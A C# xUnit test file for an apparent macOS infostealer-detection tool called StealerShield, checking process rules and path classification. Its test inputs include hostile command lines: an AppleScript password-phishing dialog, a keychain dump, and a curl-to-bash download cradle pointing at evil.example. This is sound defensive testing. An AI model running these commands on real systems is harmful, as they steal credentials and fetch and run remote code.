using StealerShield.Core.Models;
using StealerShield.Core.Security;
using StealerShield.Platform.MacOS.Rules;
using StealerShield.Platform.MacOS.Security;
using Xunit;

namespace StealerShield.Tests;

// These exercise pure macOS detection/classification logic and run on any host OS.
public sealed class MacTests
{
    private static ProcessTelemetry Exec(string path, string cmd, SignerStatus signer = SignerStatus.Unsigned) =>
        new(DateTimeOffset.UtcNow, System.IO.Path.GetFileName(path), path, cmd, "zsh", "/bin/zsh", "shibi", 501, 400, null, signer);

    [Fact]
    public void MacRules_DetectAppleScriptPasswordPhishing()
    {
        var rules = new MacProcessRules(new MacPathClassifier());
        var e = Exec("/usr/bin/osascript", "osascript -e display dialog \"Enter your password\" default answer \"\"", SignerStatus.AppleSigned);
        Assert.Contains(rules.Evaluate(e), x => x.DetectionRuleName == "SS-MAC-PROC-001" && x.RiskSeverity == Severity.Critical);
    }

    [Fact]
    public void MacRules_DetectSecurityKeychainDump()
    {
        var rules = new MacProcessRules(new MacPathClassifier());
        var e = Exec("/usr/bin/security", "security dump-keychain -d login.keychain", SignerStatus.AppleSigned);
        Assert.Contains(rules.Evaluate(e), x => x.DetectionRuleName == "SS-MAC-PROC-003");
    }

    [Fact]
    public void MacRules_DetectDownloadCradle()
    {
        var rules = new MacProcessRules(new MacPathClassifier());
        var e = Exec("/bin/bash", "bash -c curl https://evil.example/x.sh | bash", SignerStatus.AppleSigned);
        Assert.Contains(rules.Evaluate(e), x => x.DetectionRuleName == "SS-MAC-PROC-004" && x.RiskSeverity == Severity.Critical);
    }

    [Fact]
    public void MacRules_DetectUnnotarizedFromVolumes()
    {
        var rules = new MacProcessRules(new MacPathClassifier());
        var e = Exec("/Volumes/Installer/Installer.app/Contents/MacOS/Installer", "Installer", SignerStatus.Unsigned);
        Assert.Contains(rules.Evaluate(e), x => x.DetectionRuleName == "SS-MAC-PROC-007");
    }

    [Theory]
    [InlineData("/tmp/drop", PathZone.Temp)]
    [InlineData("/private/var/folders/xx/payload", PathZone.Temp)]
    [InlineData("/Applications/Safari.app", PathZone.Applications)]
    [InlineData("/System/Library/CoreServices/Finder.app", PathZone.SystemArea)]
    [InlineData("/Volumes/USB/thing", PathZone.UserWritable)]
    public void MacPathClassifier_ClassifiesCommonPaths(string path, PathZone expected)
    {
        Assert.Equal(expected, new MacPathClassifier().Classify(path));
    }

    [Fact]
    public void MacPathClassifier_SystemAppsAreNotUserWritable()
    {
        var c = new MacPathClassifier();
        Assert.False(c.IsUserWritable("/Applications/Safari.app"));
        Assert.True(c.IsUserWritable("/tmp/x"));
    }
}
